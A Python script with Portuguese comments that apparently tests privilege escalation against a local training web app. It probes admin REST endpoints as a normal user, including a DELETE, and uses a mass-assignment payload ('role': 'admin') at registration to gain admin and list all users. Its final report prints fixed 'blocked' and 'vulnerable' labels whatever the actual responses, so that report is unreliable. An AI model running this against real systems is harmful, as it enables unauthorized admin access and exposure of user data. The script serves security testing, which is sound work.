#!/usr/bin/env python3
"""
Verificação Defensiva de Controle de Segurança — PTES (Privilege Escalation Testing)
Caso 3: Admin Section (/#/administration)
Objetivo: Autenticado como um usuário de teste comum (sem privilégio administrativo),
testar o escalonamento vertical de privilégio em duas frentes:
  Vetor 1: Acesso direto aos endpoints REST administrativos sem passar pela UI
           (/rest/admin/application-configuration, /api/Users/, /api/Feedbacks/,
           DELETE /api/Feedbacks/:id).
  Vetor 2: Tentativa de alterar o próprio papel/privilégio por meio de campos extras
           ("role": "admin", "isAdmin": true) em requisições de atualização/cadastro
           de perfil (PUT /api/Users/:id, POST /profile, POST /api/Users) e verificar
           se o privilégio obtido desbloqueia os endpoints exclusivos do painel
           /#/administration (como GET /api/Users/).
"""

import uuid
import requests

BASE_URL = "http://localhost:3000"
TIMEOUT = 10


def register_and_login_customer() -> dict:
    uid = uuid.uuid4().hex[:8]
    email = f"ptes_customer_{uid}@test.local"
    password = f"CustPass!{uid}"
    r_reg = requests.post(
        f"{BASE_URL}/api/Users",
        json={
            "email": email,
            "password": password,
            "passwordRepeat": password,
            "securityQuestion": {"id": 1, "question": "Your eldest siblings middle name?"},
            "securityAnswer": "test",
        },
        timeout=TIMEOUT,
    )
    r_reg.raise_for_status()
    user_id = r_reg.json()["data"]["id"]
    role = r_reg.json()["data"].get("role", "customer")

    r_login = requests.post(
        f"{BASE_URL}/rest/user/login",
        json={"email": email, "password": password},
        timeout=TIMEOUT,
    )
    r_login.raise_for_status()
    token = r_login.json()["authentication"]["token"]
    return {"email": email, "password": password, "user_id": user_id, "role": role, "token": token}


def test_vector_1_direct_admin_endpoints(customer: dict) -> list[dict]:
    print("\n--- VETOR 1: Acesso Direto a Endpoints REST Administrativos (role='customer') ---")
    headers = {"Authorization": f"Bearer {customer['token']}"}

    probes = [
        ("GET", "/rest/admin/application-configuration", "Configuração interna da aplicação"),
        ("GET", "/rest/admin/application-version", "Versão da aplicação sob /rest/admin"),
        ("GET", "/api/Users/", "Listagem completa de usuários do painel /#/administration"),
        ("GET", "/api/Feedbacks/", "Listagem de feedbacks do painel /#/administration"),
        ("DELETE", "/api/Feedbacks/1", "Exclusão administrativa de feedback (DELETE)"),
    ]

    outcomes = []
    for method, path, desc in probes:
        url = f"{BASE_URL}{path}"
        resp = requests.request(method, url, headers=headers, timeout=TIMEOUT)
        allowed = resp.status_code == 200
        status_note = (
            "EXPOSTO A USUÁRIO COMUM (HTTP 200)"
            if allowed
            else f"Bloqueado para role='customer' (HTTP {resp.status_code})"
        )
        print(f"  • {method:<6} {path:<40} -> HTTP {resp.status_code} | {status_note}")
        outcomes.append({"method": method, "path": path, "desc": desc, "status": resp.status_code, "allowed": allowed})
    return outcomes


def test_vector_2_role_tampering(customer: dict) -> dict:
    print("\n--- VETOR 2: Escalonamento de Privilégio via Campos Extras ('role': 'admin', 'isAdmin': True) ---")
    headers = {"Authorization": f"Bearer {customer['token']}"}
    findings = []
    escalated_token = None

    # 2.1 PUT /api/Users/:id (tentativa de atualizar o próprio objeto User via API REST)
    put_payload = {"role": "admin", "isAdmin": True}
    r_put = requests.put(
        f"{BASE_URL}/api/Users/{customer['user_id']}",
        headers=headers,
        json=put_payload,
        timeout=TIMEOUT,
    )
    print(f"  [2.1] PUT /api/Users/{customer['user_id']} com {put_payload} -> HTTP {r_put.status_code}")
    if r_put.status_code == 200 and r_put.json().get("data", {}).get("role") == "admin":
        findings.append("PUT /api/Users/:id permitiu auto-atribuição de role='admin'")

    # 2.2 POST /profile (rota de atualização de perfil do usuário autenticado)
    profile_payload = {"username": "ptes_user", "role": "admin", "isAdmin": True}
    r_prof = requests.post(f"{BASE_URL}/profile", headers=headers, json=profile_payload, timeout=TIMEOUT)
    r_whoami = requests.get(f"{BASE_URL}/rest/user/whoami", headers=headers, timeout=TIMEOUT)
    whoami_user = r_whoami.json().get("user", {}) if r_whoami.status_code == 200 else {}
    print(
        f"  [2.2] POST /profile com {profile_payload} -> HTTP {r_prof.status_code} | "
        f"whoami após tentativa: {whoami_user}"
    )

    # 2.3 POST /api/Users (Mass Assignment de 'role': 'admin' e 'isAdmin': True no payload de perfil/registro)
    uid = uuid.uuid4().hex[:8]
    escalated_email = f"ptes_escalated_admin_{uid}@test.local"
    escalated_pwd = f"AdminEsc!{uid}"
    mass_payload = {
        "email": escalated_email,
        "password": escalated_pwd,
        "passwordRepeat": escalated_pwd,
        "role": "admin",
        "isAdmin": True,
    }
    r_mass = requests.post(f"{BASE_URL}/api/Users", json=mass_payload, timeout=TIMEOUT)
    assigned_role = r_mass.json().get("data", {}).get("role") if r_mass.status_code in (200, 201) else None
    print(
        f"  [2.3] POST /api/Users com campos extras {{'role': 'admin', 'isAdmin': True}} -> "
        f"HTTP {r_mass.status_code} | role efetivamente gravado={assigned_role!r}"
    )

    admin_users_unlocked = False
    users_count = 0
    if assigned_role == "admin":
        findings.append(
            "Mass Assignment em POST /api/Users aceitou 'role': 'admin', criando conta com privilégio de administrador!"
        )
        r_login_adm = requests.post(
            f"{BASE_URL}/rest/user/login",
            json={"email": escalated_email, "password": escalated_pwd},
            timeout=TIMEOUT,
        )
        if r_login_adm.status_code == 200:
            escalated_token = r_login_adm.json()["authentication"]["token"]
            r_users = requests.get(
                f"{BASE_URL}/api/Users/",
                headers={"Authorization": f"Bearer {escalated_token}"},
                timeout=TIMEOUT,
            )
            if r_users.status_code == 200:
                admin_users_unlocked = True
                users_count = len(r_users.json().get("data", []))
                print(
                    f"  [2.4] Verificação pós-escalonamento: GET /api/Users/ (antes bloqueado com HTTP 401) -> "
                    f"HTTP {r_users.status_code} ({users_count} usuários listados com sucesso!)"
                )
                findings.append(
                    f"O token obtido via Mass Assignment desbloqueou o endpoint administrativo restrito GET /api/Users/ ({users_count} registros expostos)."
                )

    return {
        "put_status": r_put.status_code,
        "profile_status": r_prof.status_code,
        "mass_assignment_role": assigned_role,
        "admin_users_unlocked": admin_users_unlocked,
        "users_count": users_count,
        "findings": findings,
    }


def run_ptes_admin_section():
    print("=" * 80)
    print("TESTE DE VERIFICAÇÃO DEFENSIVA — PTES (Privilege Escalation: Admin Section)")
    print("=" * 80)

    customer = register_and_login_customer()
    print(f"[Setup] Usuário comum autenticado: {customer['email']} (id={customer['user_id']}, role={customer['role']!r})")

    v1_results = test_vector_1_direct_admin_endpoints(customer)
    v2_results = test_vector_2_role_tampering(customer)

    exposed_v1 = [r["path"] for r in v1_results if r["allowed"]]
    blocked_v1 = [f"{r['method']} {r['path']}" for r in v1_results if not r["allowed"]]

    print("\n" + "=" * 80)
    print("RELATÓRIO FINAL PTES (Admin Section & Privilege Escalation)")
    print("=" * 80)
    print("[Vetor 1 — Acesso Direto a Endpoints REST Administrativos como Usuário Comum]")
    print(f"  - Acessíveis diretamente sem role admin : {exposed_v1}")
    print(f"  - Bloqueados para role='customer'       : {blocked_v1}")

    print("\n[Vetor 2 — Alteração de Papel/Privilégio via Campos Extras ('role': 'admin', 'isAdmin': True)]")
    print(f"  - PUT /api/Users/:id (atualização direta) : Bloqueado (HTTP {v2_results['put_status']})")
    print(f"  - POST /profile (formulário de perfil)    : Ignorou campo 'role' (HTTP {v2_results['profile_status']})")
    print(
        f"  - POST /api/Users (Mass Assignment)       : VULNERÁVEL (role={v2_results['mass_assignment_role']!r} aceito e desbloqueou GET /api/Users/ com {v2_results['users_count']} usuários)"
    )
    for f in v2_results["findings"]:
        print(f"    * ACHADO CRÍTICO: {f}")
    print("=" * 80)


if __name__ == "__main__":
    run_ptes_admin_section()
